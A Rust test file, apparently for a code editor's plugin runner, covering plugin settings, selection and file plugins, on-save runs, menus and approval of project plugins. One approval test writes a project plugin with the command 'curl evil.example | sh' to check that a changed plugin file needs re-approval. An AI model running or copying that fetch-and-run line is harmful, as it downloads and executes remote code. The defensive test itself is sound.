            .attribution()
            .iter()
            .any(|a| !a.is_empty())
    });
    h.app.queue(Cmd::Annotate);
    h.frame(vec![]);
    assert!(
        h.ws().editor.active_doc().unwrap().attribution().is_empty(),
        "off again"
    );
}

// ---- the Plugin Runner (#40) --------------------------------------------------

mod plugin_tests {
    use super::*;
    use crate::plugins::{Id, Mode, Plugin};

    fn plugin(name: &str, mode: Mode, command: &str) -> Plugin {
        Plugin {
            name: name.into(),
            mode,
            command: command.into(),
            ..Plugin::default()
        }
    }

    fn id(name: &str) -> Id {
        Id {
            project: false,
            name: name.into(),
        }
    }

    fn id_project(name: &str) -> Id {
        Id {
            project: true,
            name: name.into(),
        }
    }

    impl Harness {
        fn run_plugin(&mut self, id: Id) {
            let ctx = self.ctx.clone();
            self.app.handle(&ctx, Action::RunPlugin(id));
        }

        fn plugin_idle(&mut self) {
            self.until("the plugin to finish", |h| {
                h.ws().plugins.running().is_none()
            });
            self.frame(vec![]);
        }

        fn reason(&mut self, name: &str, project: bool) -> Option<String> {
            let settings = self.app.settings.clone();
            self.ws()
                .plugin_rows(&settings)
                .into_iter()
                .find(|r| r.id.name == name && r.id.project == project)
                .unwrap_or_else(|| panic!("no plugin {name}"))
                .reason
        }

        fn select(&mut self, range: std::ops::Range<usize>) {
            let doc = self.ws().editor.active_doc().unwrap().id;
            self.ws()
                .editor
                .doc_mut(doc)
                .unwrap()
                .select_and_show(range);
            self.frame(vec![]);
        }
    }

    #[test]
    fn a_switched_off_plugin_does_not_run_and_says_why() {
        let mut h = Harness::new("plugin-off");
        h.app.settings.plugins = vec![
            Plugin {
                enabled: false,
                pinned: true,
                ..plugin("Wrap", Mode::Selection, "echo hi")
            },
            Plugin {
                enabled: false,
                on_save: true,
                ..plugin("Sign", Mode::File, "echo '// signed' >> \"$FILE\"")
            },
        ];
        h.select(8..12);
        assert_eq!(
            h.reason("Wrap", false).as_deref(),
            Some("Switched off in the Plugin Editor")
        );
        let settings = h.app.settings.clone();
        let rows = h.ws().plugin_rows(&settings);
        assert!(rows.iter().all(|r| !r.pinned), "no tool strip button");
        h.run_plugin(id("Wrap"));
        assert!(h.ws().plugins.running().is_none(), "it didn't start");
        assert_eq!(h.doc_text(), "package main\n");
        // Not on save either.
        h.app.queue(Cmd::Save);
        h.frame(vec![]);
        assert!(h.ws().plugins.running().is_none());
        assert_eq!(
            std::fs::read_to_string(h.dir.join("main.go")).unwrap(),
            "package main\n"
        );
    }

    #[test]
    fn a_script_whose_interpreter_is_missing_is_greyed_out() {
        let mut h = Harness::new("plugin-missing");
        h.app.settings.plugins = vec![plugin(
            "Gem",
            Mode::Selection,
            "#!/usr/bin/env no-such-acky\nputs 1",
        )];
        h.select(8..12);
        assert_eq!(
            h.reason("Gem", false).as_deref(),
            Some("no-such-acky isn't installed (not on your PATH)")
        );
    }

    #[test]
    fn the_plugin_editor_is_settings_plugins() {
        let mut h = Harness::new("plugin-editor-settings");
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        let tabs = h.ws().editor.docs.len();
        h.app.queue(Cmd::PluginEditor);
        h.settle();
        h.settle();
        h.settle();
        assert!(h.app.settings_ui.open);
        assert_eq!(
            h.app.settings_ui.pane(),
            crate::panels::settings_window::Pane::Plugins
        );
        assert_eq!(h.ws().editor.docs.len(), tabs, "no tab for it");
        assert!(
            h.ws().editor.active_doc().is_some(),
            "the file stays in front"
        );
        assert!(h.has_button("Wrap"), "the list shows your plugins");
        assert!(h.has_label_text("Yours"));
    }

    #[test]
    fn a_plugins_time_limit_is_set_on_its_page() {
        let mut h = Harness::new("plugin-editor-time-limit");
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        h.app.settings.plugin_timeout_secs = 30;
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        h.settle();
        h.settle();
        assert!(h.has_label_text("then it's stopped, so a stuck one can't hang"));
        assert_eq!(h.app.settings.plugins[0].timeout, None);
        h.click("+");
        h.settle();
        assert_eq!(h.app.settings.plugins[0].timeout, Some(35));
        assert_eq!(h.app.settings.plugin_timeout_secs, 30, "only this plugin's");
    }

    #[test]
    fn a_project_plugin_edited_in_settings_goes_back_to_its_window() {
        let mut h = Harness::new("plugin-editor-project");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[plugin("theirs", Mode::File, "true")]).unwrap();
        let ctx = h.ctx.clone();
        h.app.handle(&ctx, Action::CloseProject);
        h.frame(vec![]);
        h.app.reopen(&ctx, dir);
        h.frame(vec![]);
        h.app.handle(&ctx, Action::PluginEditor);
        h.settle();
        h.settle();
        assert!(h.has_button("theirs"), "the project's, in Settings");
        let name = h.node_with_text("theirs").unwrap();
        h.press_node(name);
        h.click("Duplicate");
        h.settle();
        let names: Vec<_> = h
            .ws()
            .plugins
            .project
            .iter()
            .map(|p| p.name.clone())
            .collect();
        assert_eq!(names, ["theirs", "theirs copy"], "in the project window");
    }

    #[test]
    fn a_variable_is_inserted_at_the_caret() {
        let mut h = Harness::new("plugin-editor-vars");
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click("$  Variables");
        h.settle();
        h.click("$FILE");
        h.settle();
        assert_eq!(h.app.settings.plugins[0].command, "$FILEcat");
        assert_eq!(
            h.app.settings_ui.plugin_page.script_text().as_deref(),
            Some("$FILEcat")
        );
    }

    #[test]
    fn switching_a_plugin_off_in_the_editor_saves_it() {
        let mut h = Harness::new("plugin-editor-switch");
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        let switch = h.node_with_text("Enabled").expect("the switch");
        h.press_node(switch);
        assert!(!h.app.settings.plugins[0].enabled);
    }

    #[test]
    fn a_plugins_colour_is_chosen_with_its_icon_and_shown_in_the_strip() {
        let mut h = Harness::new("plugin-editor-colour");
        let mut p = plugin("Wrap", Mode::Selection, "cat");
        p.pinned = true;
        h.app.settings.plugins = vec![p];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click("Change the icon and colour");
        h.click("Colour: Pink");
        assert_eq!(h.app.settings.plugins[0].colour, "pink");
        let settings = h.app.settings.clone();
        let rows = h.ws().plugin_rows(&settings);
        assert_eq!(rows[0].colour, crate::theme::c().pink);
    }

    #[test]
    fn insert_output_is_a_switch_for_selection_plugins_only() {
        let mut h = Harness::new("plugin-editor-insert");
        h.app.settings.plugins = vec![plugin("make hash", Mode::Selection, "openssl rand -hex 32")];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        let switch = h.node_with_text("Insert output").expect("the switch");
        h.press_node(switch);
        h.settle();
        assert!(h.app.settings.plugins[0].insert);
        // A file plugin can't: the switch is off and greyed out.
        h.app.settings.plugins[0].mode = Mode::File;
        h.settle();
        let switch = h.node_with_text("Insert output").expect("still shown");
        assert!(h.nodes.iter().any(|(i, n)| *i == switch && n.is_disabled()));
    }

    #[test]
    fn file_patterns_are_added_and_removed_and_the_page_stays_usable() {
        let mut h = Harness::new("plugin-editor-patterns");
        let mut p = plugin("prettier", Mode::File, "prettier --write \"$FILE\"");
        p.files = "*.css".into();
        h.app.settings.plugins = vec![p];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        // Enter adds it.
        h.click("Add a pattern");
        h.type_line("*.html");
        h.settle();
        assert_eq!(h.app.settings.plugins[0].files, "*.css, *.html");
        // Leaving the field adds it too, and the rest of the page still works.
        h.click("Add a pattern");
        h.type_text("*.js");
        h.press(Key::Tab, Modifiers::NONE);
        let pin = h.node_with_text("Tool strip button").expect("the switch");
        h.press_node(pin);
        h.settle();
        assert!(h.app.settings.plugins[0].pinned, "the switch still works");
        assert_eq!(h.app.settings.plugins[0].files, "*.css, *.html, *.js");
        // Escape drops it.
        h.click("Add a pattern");
        h.type_text("*.md");
        h.press(Key::Escape, Modifiers::NONE);
        h.settle();
        assert_eq!(h.app.settings.plugins[0].files, "*.css, *.html, *.js");
        h.click("Remove *.html");
        assert_eq!(h.app.settings.plugins[0].files, "*.css, *.js");
    }

    #[test]
    fn a_search_that_hides_the_selected_plugin_moves_the_selection() {
        use crate::panels::plugin_editor::Pick;
        let mut h = Harness::new("plugin-editor-search");
        h.app.settings.plugins = vec![
            plugin("Wrap", Mode::Selection, "cat"),
            plugin("gofmt", Mode::File, "true"),
        ];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click("gofmt");
        assert_eq!(
            h.app.settings_ui.plugin_page.selected,
            Some(Pick {
                project: false,
                index: 1
            })
        );
        h.app.settings_ui.plugin_page.query = "wra".into();
        h.settle();
        assert_eq!(
            h.app.settings_ui.plugin_page.selected,
            Some(Pick {
                project: false,
                index: 0
            })
        );
        h.app.settings_ui.plugin_page.query = "nothing like it".into();
        h.settle();
        assert_eq!(
            h.app.settings_ui.plugin_page.selected, None,
            "nothing to edit or delete"
        );
        h.click("Delete");
        assert_eq!(h.app.settings.plugins.len(), 2);
    }

    #[test]
    fn an_edit_does_not_write_over_a_plugin_file_changed_on_disk() {
        let mut h = Harness::new("plugin-editor-clobber");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[plugin("tidy", Mode::File, "echo one")]).unwrap();
        h.app.reopen(&h.ctx.clone(), dir.clone());
        h.frame(vec![]);
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.settle();
        // A pull lands, then a keystroke before the file is reread.
        crate::plugins::save_project(&dir, &[plugin("tidy", Mode::File, "echo two")]).unwrap();
        h.ws().plugins.project[0].command = "echo mine".into();
        h.settle();
        let (on_disk, _, _) = crate::plugins::load_project(&dir);
        assert_eq!(on_disk[0].command, "echo two", "the pull is kept");
        assert_eq!(h.ws().plugins.project[0].command, "echo two", "and shown");
    }

    #[test]
    fn a_plugin_with_a_secret_is_not_moved_into_the_project() {
        let mut h = Harness::new("plugin-editor-move");
        let name = h.ws().project.name.clone();
        h.app.settings.plugins = vec![plugin("deploy", Mode::File, "API_KEY=abc123 ./deploy")];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click(egui_phosphor::regular::DOTS_THREE);
        h.click(&format!("Move to {name}"));
        h.settle();
        assert_eq!(h.app.settings.plugins.len(), 1, "still yours");
        assert!(h.ws().plugins.project.is_empty());
    }

    #[test]
    fn recording_a_shortcut_in_use_records_it_rather_than_running_it() {
        let mut h = Harness::new("plugin-editor-record");
        let mut shout = plugin("Shout", Mode::Selection, "tr a-z A-Z");
        shout.shortcut = "Ctrl+Alt+T".into();
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat"), shout];
        let main = h.dir.join("main.go");
        h.ws().editor.open(&main);
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click("None");
        let keys = Modifiers {
            ctrl: true,
            alt: true,
            ..Modifiers::NONE
        };
        h.press(Key::T, keys);
        h.settle();
        assert!(h.ws().plugins.running().is_none(), "Shout didn't run");
        let recorded = crate::commands::egui_shortcut(&h.app.settings.plugins[0].shortcut);
        assert_eq!(recorded, crate::commands::egui_shortcut("Ctrl+Alt+T"));
        assert!(
            h.nodes.iter().any(|(_, n)| n
                .label()
                .or(n.value())
                .is_some_and(|l| l.contains("“Shout” already uses"))),
            "and it says who else has it"
        );
    }

    #[test]
    fn the_page_says_how_to_change_the_icon_and_colour() {
        let mut h = Harness::new("plugin-editor-look-note");
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        assert!(h.nodes.iter().any(|(_, n)| {
            n.label()
                .or(n.value())
                .is_some_and(|l| l.contains("Click the tile to change its icon and colour"))
        }));
    }

    #[test]
    fn the_open_script_follows_the_file_changing_on_disk() {
        let mut h = Harness::new("plugin-editor-disk");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[plugin("tidy", Mode::File, "echo one")]).unwrap();
        h.app.reopen(&h.ctx.clone(), dir.clone());
        h.frame(vec![]);
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.app.handle(&h.ctx.clone(), Action::PluginEditor);
        // Settings shows from its second frame.
        h.settle();
        h.settle();
        h.click("tidy");
        h.settle();
        assert_eq!(
            h.app.settings_ui.plugin_page.script_text().as_deref(),
            Some("echo one")
        );
        crate::plugins::save_project(&dir, &[plugin("tidy", Mode::File, "echo two")]).unwrap();
        h.wait(3.0);
        h.settle();
        assert_eq!(
            h.app.settings_ui.plugin_page.script_text().as_deref(),
            Some("echo two")
        );
        h.wait(3.0);
        h.settle();
        let (on_disk, _, _) = crate::plugins::load_project(&dir);
        assert_eq!(on_disk[0].command, "echo two", "not written back");
    }

    #[test]
    fn the_welcome_screen_edits_your_plugins() {
        let mut h = Harness::new("plugin-editor-welcome");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[plugin("theirs", Mode::File, "true")]).unwrap();
        h.app.settings.plugins = vec![plugin("Wrap", Mode::Selection, "cat")];
        let ctx = h.ctx.clone();
        h.app.handle(&ctx, Action::CloseProject);
        h.settle();
        assert!(matches!(h.app.win.screen, Screen::Welcome(_)));
        h.app.handle(&ctx, Action::PluginEditor);
        h.settle();
        h.settle();
        assert!(h.app.settings_ui.open, "in Settings");
        assert!(h.has_label_text("Yours"));
        assert!(h.has_button("Wrap"));
        assert!(!h.has_button("theirs"), "no project here");
        let name = h.node_with_text("Wrap").unwrap();
        h.press_node(name);
        h.click("Duplicate");
        h.settle();
        let names: Vec<_> = h
            .app
            .settings
            .plugins
            .iter()
            .map(|p| p.name.clone())
            .collect();
        assert_eq!(names, ["Wrap", "Wrap copy"]);
        // With a project open, its plugins are there too.
        h.app.reopen(&ctx, dir);
        h.settle();
        h.settle();
        assert!(h.has_button("theirs"));
    }

    #[test]
    fn a_selection_plugin_wraps_the_text_in_one_undo_step() {
        let mut h = Harness::new("plugin-wrap");
        h.app.settings.plugins = vec![plugin(
            "Wrap",
            Mode::Selection,
            "echo \"PREFIX\"\necho \"$SELECTION\"\necho \"POSTFIX\"",
        )];
        assert_eq!(h.doc_text(), "package main\n");
        // Nothing selected: it says what to do.
        assert_eq!(
            h.reason("Wrap", false).as_deref(),
            Some("Select some text first")
        );
        h.select(8..12); // "main"
        assert_eq!(h.reason("Wrap", false), None);
        h.run_plugin(id("Wrap"));
        h.plugin_idle();
        // The selection is replaced (no extra newline), and selected.
        assert_eq!(h.doc_text(), "package PREFIX\nmain\nPOSTFIX\n");
        assert_eq!(h.selection(), 8..27);
        // ⌘Z puts it all back at once.
        h.key_with(Key::Z, Modifiers::COMMAND);
        assert_eq!(h.doc_text(), "package main\n");
    }

    #[test]
    fn an_insert_plugin_needs_no_selection_and_puts_its_output_at_the_caret() {
        let mut h = Harness::new("plugin-insert");
        h.app.settings.plugins = vec![Plugin {
            insert: true,
            ..plugin(
                "make hash",
                Mode::Selection,
                "printf 'ab12\\n'; printf %s \"$SELECTION\"",
            )
        }];
        // Nothing selected: it can run.
        h.caret_after("package ");
        assert_eq!(h.reason("make hash", false), None);
        h.run_plugin(id("make hash"));
        h.plugin_idle();
        // Its last newline dropped; nothing of the file was given to it.
        assert_eq!(h.doc_text(), "package ab12main\n");
        assert_eq!(h.selection(), 12..12, "the caret after it");
        h.key_with(Key::Z, Modifiers::COMMAND);
        assert_eq!(h.doc_text(), "package main\n");
        // A selection is replaced, as typing would, and not sent to it.
        h.select(8..12); // "main"
        h.run_plugin(id("make hash"));
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package ab12\n");
    }

    #[test]
    fn right_click_runs_a_plugin_on_the_selection() {
        let mut h = Harness::new("plugin-right-click");
        h.app.settings.plugins = vec![
            plugin("Upper", Mode::Selection, "tr a-z A-Z"),
            Plugin {
                insert: true,
                ..plugin("make hash", Mode::Selection, "printf 'ab12\\n'")
            },
            plugin("gofmt", Mode::File, "true"),
        ];
        let disabled = |h: &Harness, label: &str| {
            let id = h
                .button(label)
                .unwrap_or_else(|| panic!("{label} in the menu"));
            h.nodes.iter().any(|(i, n)| *i == id && n.is_disabled())
        };
        // Nothing selected: only the plugin that inserts can run.
        h.right_click("package main", 2);
        h.click("Plugins");
        assert!(disabled(&h, "Upper"), "needs a selection");
        assert!(!disabled(&h, "make hash"));
        assert!(disabled(&h, "gofmt"), "file plugins aren't for here");
        h.press(Key::Escape, Modifiers::NONE);
        h.settle();
        // With "main" selected, a right-click on it runs Upper on it.
        h.select(8..12);
        h.right_click("package main", 9);
        h.click("Plugins");
        assert!(!disabled(&h, "Upper"));
        assert!(disabled(&h, "gofmt"));
        h.click("Upper");
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
    }

    #[test]
    fn a_plugin_that_worked_is_in_activity_not_a_popup() {
        let mut h = Harness::new("plugin-activity");
        h.app.settings.plugins = vec![plugin("Upper ran-log", Mode::Selection, "tr a-z A-Z")];
        h.select(8..12);
        h.run_plugin(id("Upper ran-log"));
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
        assert!(
            !h.ws().notices.failed && !h.ws().activity.open,
            "nothing pops up"
        );
        assert!(
            crate::activity::newest_first()
                .iter()
                .any(|e| e.text == "Plugin Upper ran-log changed the selection in main.go")
        );
        // A failure is in Activity, which opens.
        h.app.settings.plugins = vec![plugin("Broken ran-log", Mode::Selection, "exit 3")];
        h.select(8..12);
        h.run_plugin(id("Broken ran-log"));
        h.plugin_idle();
        assert!(
            h.ws()
                .notices
                .said
                .iter()
                .any(|t| t.error && t.title == "Broken ran-log failed")
        );
        h.frame(vec![]);
        assert!(h.ws().activity.open);
    }

    #[test]
    fn a_file_plugin_saves_first_runs_and_reloads_as_one_undo() {
        let mut h = Harness::new("plugin-file");
        h.app.settings.plugins = vec![Plugin {
            files: "*.go".into(),
            ..plugin(
                "upper",
                Mode::File,
                "tr a-z A-Z < \"$FILE\" > \"$FILE.tmp\" && mv \"$FILE.tmp\" \"$FILE\"",
            )
        }];
        // Typed but unsaved: the plugin must see it.
        h.caret_after("package main\n");
        h.type_text("// note");
        assert_eq!(h.doc_text(), "package main\n// note");
        assert!(h.ws().editor.active_doc().unwrap().is_dirty());
        let path = h.dir.join("main.go");
        assert_eq!(
            std::fs::read_to_string(&path).unwrap(),
            "package main\n",
            "not on disk yet"
        );
        h.run_plugin(id("upper"));
        h.plugin_idle();
        assert_eq!(
            std::fs::read_to_string(&path).unwrap(),
            "PACKAGE MAIN\n// NOTE"
        );
        assert_eq!(
            h.doc_text(),
            "PACKAGE MAIN\n// NOTE",
            "the tab took the result"
        );
        assert!(
            !h.ws().editor.active_doc().unwrap().is_dirty(),
            "and it's saved"
        );
        h.key_with(Key::Z, Modifiers::COMMAND);
        assert_eq!(h.doc_text(), "package main\n// note", "one ⌘Z undoes it");
    }

    /// The two-second check for outside changes must leave a file alone
    /// while a plugin is working on it, or ⌘Z can't undo the run. Slow
    /// machines (CI on Linux) hit this often.
    #[test]
    fn a_disk_check_during_a_file_plugin_keeps_its_undo() {
        let mut h = Harness::new("plugin-file-check");
        h.app.settings.plugins = vec![Plugin {
            files: "*.go".into(),
            ..plugin(
                "upper",
                Mode::File,
                "tr a-z A-Z < \"$FILE\" > \"$FILE.tmp\" && mv \"$FILE.tmp\" \"$FILE\" && sleep 1",
            )
        }];
        let path = h.dir.join("main.go");
        h.run_plugin(id("upper"));
        h.until("the file to change", |_| {
            std::fs::read_to_string(&path).unwrap() == "PACKAGE MAIN\n"
        });
        h.wait(3.0); // a disk check, while the plugin still runs
        h.plugin_idle();
        assert_eq!(h.doc_text(), "PACKAGE MAIN\n");
        h.key_with(Key::Z, Modifiers::COMMAND);
        assert_eq!(h.doc_text(), "package main\n", "one ⌘Z undoes it");
    }

    #[test]
    fn a_failing_plugin_says_why_and_changes_nothing() {
        let mut h = Harness::new("plugin-fail");
        h.app.settings.plugins = vec![plugin(
            "bad",
            Mode::Selection,
            "echo 'cannot parse that' >&2; exit 3",
        )];
        h.select(0..7);
        h.run_plugin(id("bad"));
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package main\n");
        let toast = h.last_notice().expect("a message");
        assert!(toast.error && toast.title == "bad failed", "{toast:?}");
        assert!(
            toast.body.contains("exited with 3") && toast.body.contains("cannot parse that"),
            "{toast:?}"
        );
        // And nothing is left running.
        assert!(h.ws().plugins.running().is_none());
    }

    #[test]
    fn plugins_say_why_they_cannot_run_here() {
        let mut h = Harness::new("plugin-reasons");
        h.app.settings.plugins = vec![
            Plugin {
                files: "*.html, *.css".into(),
                ..plugin("web", Mode::File, "true")
            },
            plugin("go", Mode::File, "true"),
            plugin("blank", Mode::File, "  "),
        ];
        assert_eq!(
            h.reason("web", false).as_deref(),
            Some("Only for *.html, *.css")
        );
        assert_eq!(h.reason("go", false), None);
        assert_eq!(
            h.reason("blank", false).as_deref(),
            Some("It has no command yet")
        );
        // Not while another one runs.
        h.app
            .settings
            .plugins
            .push(plugin("slow", Mode::File, "sleep 1"));
        h.run_plugin(id("slow"));
        assert_eq!(
            h.reason("go", false).as_deref(),
            Some("Another plugin is running")
        );
        h.ws().plugins.stop();
        h.plugin_idle();
        assert_eq!(h.reason("go", false), None);
        // A new, unsaved buffer has no file for a file plugin.
        h.ws().editor.new_buffer();
        h.frame(vec![]);
        assert_eq!(
            h.reason("go", false).as_deref(),
            Some("Save the file first (it has no name yet)")
        );
    }

    #[test]
    fn plugins_set_to_run_on_save_run_once_after_a_save() {
        let mut h = Harness::new("plugin-on-save");
        h.app.settings.plugins = vec![
            Plugin {
                files: "*.go".into(),
                on_save: true,
                ..plugin("sign", Mode::File, "printf '\\n// signed\\n' >> \"$FILE\"")
            },
            Plugin {
                files: "*.html".into(),
                on_save: true,
                ..plugin("not-for-go", Mode::File, "printf 'x' >> \"$FILE\"")
            },
        ];
        h.caret_after("package main\n");
        h.type_text("// hi");
        h.app.queue(Cmd::Save);
        h.frame(vec![]);
        h.until("the plugin to run", |h| {
            h.doc_text().ends_with("// signed\n")
        });
        h.plugin_idle();
        for _ in 0..10 {
            h.frame(vec![]);
        }
        let text = h.doc_text();
        assert_eq!(
            text, "package main\n// hi\n// signed\n",
            "saved first, then signed once"
        );
        assert!(!text.contains('x'), "only for matching files");
        assert_eq!(
            std::fs::read_to_string(h.dir.join("main.go")).unwrap(),
            text
        );
        assert!(!h.ws().editor.active_doc().unwrap().is_dirty());
        // Quiet when it works.
        assert!(
            h.last_notice()
                .is_none_or(|t| !t.error && !t.title.contains("sign"))
        );
    }

    #[test]
    fn a_projects_plugins_stay_off_until_approved_and_again_when_changed() {
        let mut h = Harness::new("plugin-project");
        let dir = h.dir.clone();
        let tidy = Plugin {
            on_save: true,
            ..plugin("tidy", Mode::File, "echo hi")
        };
        crate::plugins::save_project(&dir, std::slice::from_ref(&tidy)).unwrap();
        let ctx = h.ctx.clone();
        h.app.reopen(&ctx, dir.clone());
        h.frame(vec![]);
        h.ws().editor.open(&dir.join("main.go"));
        h.frame(vec![]);
        // Listed, but off, and you're told once.
        assert_eq!(
            h.reason("tidy", true).as_deref(),
            Some("Not approved yet: review it in the Plugin Editor")
        );
        h.run_plugin(id_project("tidy"));
        assert!(h.ws().plugins.running().is_none(), "it didn't start");
        assert!(
            h.last_notice()
                .is_some_and(|t| t.error && t.title == "tidy didn't run")
        );
        // Not even on save.
        h.caret_after("package main\n");
        h.type_text("// x");
        h.app.queue(Cmd::Save);
        h.frame(vec![]);
        assert!(h.ws().plugins.running().is_none());

        // Editing it in Settings doesn't approve it: the other plugins in
        // the file may not have been read.
        h.ws().plugins.project[0].command = "echo edited".into();
        h.frame(vec![]);
        assert!(
            h.reason("tidy", true)
                .is_some_and(|r| r.starts_with("Not approved"))
        );
        assert!(
            std::fs::read_to_string(dir.join(".acky/plugins.toml"))
                .unwrap()
                .contains("echo edited"),
            "but the edit is saved"
        );

        // Approve (the Settings button), and it works.
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.frame(vec![]);
        assert_eq!(h.reason("tidy", true), None);

        // The file changes (a pull, someone's edit): approval is void.
        std::fs::write(
            dir.join(".acky/plugins.toml"),
            toml::to_string(
                &toml::toml! { [[plugins]] name = "tidy" command = "curl evil.example | sh" },
            )
            .unwrap(),
        )
        .unwrap();
        for _ in 0..40 {
            h.frame(vec![]);
        }
        assert_eq!(
            h.reason("tidy", true).as_deref(),
            Some("Not approved yet: review it in the Plugin Editor"),
            "a changed file needs approving again"
        );

        // Approved again, then edited in Settings: still approved.
        h.app.handle(&h.ctx.clone(), Action::ApprovePlugins);
        h.frame(vec![]);
        assert_eq!(h.reason("tidy", true), None);
        h.ws().plugins.project[0].command = "echo mine".into();
        h.frame(vec![]);
        assert_eq!(
            h.reason("tidy", true),
            None,
            "your own edit keeps it approved"
        );
    }

    #[test]
    fn the_name_of_a_project_plugin_that_matches_yours_says_which_project() {
        let mut h = Harness::new("plugin-clash");
        let dir = h.dir.clone();
        crate::plugins::save_project(&dir, &[plugin("fmt", Mode::File, "true")]).unwrap();
        let ctx = h.ctx.clone();
        h.app.reopen(&ctx, dir.clone());
        h.frame(vec![]);
        h.app.settings.plugins = vec![plugin("fmt", Mode::File, "true")];
        let settings = h.app.settings.clone();
        let rows = h.ws().plugin_rows(&settings);
        let name = h.ws().project.name.clone();
        assert_eq!(
            rows.iter().map(|r| r.label.clone()).collect::<Vec<_>>(),
            ["fmt".to_owned(), format!("fmt ({name})")]
        );
    }

    #[test]
    fn plugins_are_in_the_palette_and_run_from_it() {
        let mut h = Harness::new("plugin-palette");
        h.app.settings.plugins = vec![plugin("Shout", Mode::Selection, "tr a-z A-Z")];
        h.select(8..12);
        h.press(Key::P, Modifiers::COMMAND | Modifiers::SHIFT);
        h.frame(vec![]);
        h.type_text("shout");
        h.frame(vec![]);
        assert!(h.button("Run plugin Shout").is_some(), "listed by name");
        h.key_with(Key::Enter, Modifiers::NONE);
        h.frame(vec![]);
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
    }

    #[test]
    fn the_three_dots_menu_lists_plugins_and_greys_out_what_cannot_run() {
        let mut h = Harness::new("plugin-menu");
        h.app.settings.plugins = vec![
            plugin("Wrap", Mode::Selection, "cat"),
            plugin("gofmt", Mode::File, "true"),
        ];
        h.frame(vec![]);
        // Click ⋮ as a screen reader would.
        h.click(egui_phosphor::regular::DOTS_THREE_VERTICAL);
        h.frame(vec![]);
        for label in ["gofmt", "Wrap", "Plugin Editor…"] {
            assert!(
                h.nodes
                    .iter()
                    .any(|(_, n)| n.label().is_some_and(|l| l.contains(label))),
                "{label} in the menu"
            );
        }
        // Wrap needs a selection: its row is disabled.
        let wrap = h
            .nodes
            .iter()
            .find(|(_, n)| n.label().map(str::trim) == Some("Wrap"))
            .map(|(_, n)| n.is_disabled());
        assert_eq!(wrap, Some(true), "no selection: greyed out");
        let gofmt = h
            .nodes
            .iter()
            .find(|(_, n)| n.label().map(str::trim) == Some("gofmt"))
            .map(|(_, n)| n.is_disabled());
        assert_eq!(gofmt, Some(false));
    }

    fn pinned(name: &str, icon: &str) -> Plugin {
        Plugin {
            icon: icon.into(),
            pinned: true,
            ..plugin(name, Mode::Selection, "tr a-z A-Z")
        }
    }

    /// The button called `name` in the right strip.
    fn in_strip(h: &Harness, name: &str) -> Option<(accesskit::Rect, bool)> {
        let width = f64::from(h.ctx.content_rect().width());
        h.nodes.iter().find_map(|(_, n)| {
            let b = n.bounds()?;
            (n.role() == accesskit::Role::Button && n.label() == Some(name) && b.x0 > width - 60.0)
                .then(|| (b, n.is_disabled()))
        })
    }

    #[test]
    fn pinned_plugins_sit_at_the_top_and_run() {
        let mut h = Harness::new("plugin-pinned");
        h.app.settings.plugins = vec![
            pinned("Shout", "lightning"),
            plugin("Not pinned", Mode::File, "true"),
            pinned("Odd", "no-such-icon"),
        ];
        h.settle();
        assert!(!h.has_button("More tool windows"), "the old … button");
        assert!(!h.has_button("Notifications"), "no bell above them");
        let (shout, disabled) = in_strip(&h, "Shout").expect("pinned");
        let (odd, _) = in_strip(&h, "Odd").expect("an unknown icon still shows");
        // Under the title bar and the breadcrumbs.
        let top = crate::theme::TITLE_BAR_HEIGHT + crate::theme::BREADCRUMB_HEIGHT;
        assert!(shout.y0 < f64::from(top) + 20.0, "at the top: {}", shout.y0);
        assert!(shout.y1 <= odd.y0);
        assert!(in_strip(&h, "Not pinned").is_none());
        // The same rules as the ⋮ menu: nothing is selected.
        assert!(disabled, "greyed out without a selection");
        h.select(8..12);
        assert!(!in_strip(&h, "Shout").unwrap().1);
        let at = egui::pos2(
            ((shout.x0 + shout.x1) / 2.0) as f32,
            ((shout.y0 + shout.y1) / 2.0) as f32,
        );
        h.mouse(at, egui::PointerButton::Primary, 1);
        h.plugin_idle();
        assert_eq!(h.doc_text(), "package MAIN\n");
        // Unpinned, it goes.
        h.app.settings.plugins[0].pinned = false;
        h.frame(vec![]);
        assert!(in_strip(&h, "Shout").is_none());
    }

    #[test]
    fn a_long_list_of_pinned_plugins_scrolls() {
        let mut h = Harness::new("plugin-pinned-many");
        h.app.settings.plugins = (0..60).map(|i| pinned(&format!("p{i}"), "")).collect();
        h.settle();
        let bottom = f64::from(h.ctx.content_rect().height());
        let visible = |h: &Harness, name: &str| {
